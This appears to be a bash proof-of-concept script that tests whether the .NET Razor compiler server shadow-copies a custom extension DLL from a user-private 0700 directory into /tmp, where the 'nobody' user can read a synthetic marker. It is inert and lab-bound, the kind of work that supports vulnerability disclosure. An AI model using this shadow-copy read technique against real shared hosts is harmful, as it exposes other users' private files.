#!/usr/bin/env bash
# V4-H066 round 3 follow-up: inert synthetic private Razor-extension shadow-copy probe.
# No external target, credential, or customer data. Ephemeral GitHub-hosted Ubuntu runner only.
set -uo pipefail

DOTNET_ROOT="${DOTNET_ROOT:-$(dirname "$(readlink -f "$(which dotnet)")")}"
export DOTNET_ROOT
RUNNER_GROUP="$(id -gn runner)"

run_as_runner() {
  runuser -u runner -- env HOME=/home/runner PATH="$PATH" DOTNET_ROOT="$DOTNET_ROOT" DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 TMPDIR=/tmp bash -c "$1"
}

clean_razor() { rm -rf /tmp/Razor-Server /tmp/Razor 2>/dev/null || true; }
kill_server() {
  pkill -f 'rzc.dll server' 2>/dev/null || true
  sleep 1
  echo "remaining rzc servers:"; ps aux | grep 'rzc.dll server' | grep -v grep || true
}

make_proj() {
  local v="$1" dir="$2"
  rm -rf "$dir"; mkdir -p "$dir"
  chown runner:"$RUNNER_GROUP" "$dir"
  printf '{\n  "sdk": { "version": "%s", "rollForward": "Disable" }\n}\n' "$v" > "$dir/global.json"
  chown runner:"$RUNNER_GROUP" "$dir/global.json"
  echo "--- make_proj $v $dir ---"
  run_as_runner "cd '$dir' && dotnet --version && dotnet new webapp -n RZProbe -o . --no-restore" 2>&1 | tail -4
}

build_proj() {
  local dir="$1" use="$2" umaskv="${3:-0022}"
  local log="$dir/rzserver.log"
  rm -f "$log"
  run_as_runner "cd '$dir' && umask $umaskv && dotnet build -p:UseRazorSourceGenerator=$use -v:m" > "$dir/build.log" 2>&1
  local rc=$?
  echo "build rc=$rc dir=$dir UseRazorSourceGenerator=$use umask=$umaskv"
  tail -8 "$dir/build.log"
  if [ -f "$log" ]; then
    echo "--- server log key lines ---"
    grep -E 'LabExt|Verifying assembly|Waiting for new connection|Another server|Failed|Exception' "$log" | tail -20 || true
  fi
}

show_razor() {
  echo "--- razor tree (root) ---"
  find /tmp/Razor-Server /tmp/Razor -maxdepth 5 -printf '%M %u %g %s %p\n' 2>/dev/null | sort | head -80
  echo "--- razor file count: $(find /tmp/Razor-Server /tmp/Razor -type f 2>/dev/null | wc -l) ---"
}

nobody_shadow_read() {
  runuser -u nobody -- bash -c '
    set +e
    echo "access uid=$(id -u) user=$(id -un)"
    f=$(find /tmp/Razor-Server -type f -name "LabExt.dll" 2>/dev/null | head -1)
    echo "shadow_file=$f"
    if [ -n "$f" ]; then
      stat -c "%a %U:%G %F %n" "$f"
      sha256sum "$f"
      strings -el "$f" | grep -F "V4H066_PRIVATE_EXTENSION_SYNTHETIC_7f3a9c" | head -1
      echo "marker_grep_rc=$?"
    else
      echo "NO_LABEXT_SHADOW_FILE"
    fi
  ' 2>&1
}

echo "=== HOST ==="
uname -a; id
id runner 2>&1 || true
id nobody 2>&1 || true
echo "DOTNET_ROOT=$DOTNET_ROOT"
dotnet --list-sdks

echo; echo "=== build synthetic private extension assembly (net10.0, inert) ==="
rm -rf /home/runner/labext
mkdir -p /home/runner/labext
chown runner:"$RUNNER_GROUP" /home/runner/labext
printf '{\n  "sdk": { "version": "10.0.405", "rollForward": "Disable" }\n}\n' > /home/runner/labext/global.json
chown runner:"$RUNNER_GROUP" /home/runner/labext/global.json
run_as_runner "cd /home/runner/labext && dotnet new classlib -n LabExt -o . --no-restore" 2>&1 | tail -2
cat > /home/runner/labext/Marker.cs <<'CS'
namespace LabExt;
public static class Marker { public const string Value = "V4H066_PRIVATE_EXTENSION_SYNTHETIC_7f3a9c"; }
CS
chown -R runner:"$RUNNER_GROUP" /home/runner/labext
run_as_runner "cd /home/runner/labext && dotnet build -c Release -v:q" > /home/runner/labext/ext-build.log 2>&1
echo "ext build rc=$?"
tail -6 /home/runner/labext/ext-build.log

echo; echo "=== place it in a user-private (0700) source directory; remove the build output ==="
rm -rf /home/runner/private-ext
install -d -o runner -g "$RUNNER_GROUP" -m 0700 /home/runner/private-ext
install -o runner -g "$RUNNER_GROUP" -m 0444 /home/runner/labext/bin/Release/net10.0/LabExt.dll /home/runner/private-ext/LabExt.dll
rm -rf /home/runner/labext
SRC_SHA=$(sha256sum /home/runner/private-ext/LabExt.dll | awk '{print $1}')
echo "SOURCE_SHA256=$SRC_SHA"
ls -ld /home/runner/private-ext
ls -l /home/runner/private-ext/LabExt.dll
echo "source read as nobody:"
runuser -u nobody -- bash -c 'cat /home/runner/private-ext/LabExt.dll >/dev/null 2>&1; echo source_read_rc=$?' 2>&1

for v in 11.0.101 10.0.405; do
  echo; echo "########## PRIVATE EXTENSION, SDK $v, legacy Razor server path ##########"
  clean_razor; kill_server
  make_proj "$v" "/home/runner/rz-f-$v"
  PROJ_DIR="/home/runner/rz-f-$v" python3 - <<'PYEXT'
import os
p = os.path.join(os.environ['PROJ_DIR'], 'RZProbe.csproj')
s = open(p).read()
add = '''
  <PropertyGroup>
    <CustomRazorExtension>LabExt</CustomRazorExtension>
  </PropertyGroup>
  <ItemGroup>
    <RazorExtension Include="LabExt">
      <AssemblyName>LabExt</AssemblyName>
      <AssemblyFilePath>/home/runner/private-ext/LabExt.dll</AssemblyFilePath>
    </RazorExtension>
  </ItemGroup>
'''
s = s.replace('</Project>', add + '</Project>')
open(p, 'w').write(s)
print('patched', p)
PYEXT
  chown runner:"$RUNNER_GROUP" "/home/runner/rz-f-$v/RZProbe.csproj"
  build_proj "/home/runner/rz-f-$v" false 0022
  show_razor
  echo "--- source vs shadow at SDK $v ---"
  echo "source_sha=$SRC_SHA"
  nobody_shadow_read
done

echo; echo "=== cleanup ==="
kill_server
clean_razor
echo DONE
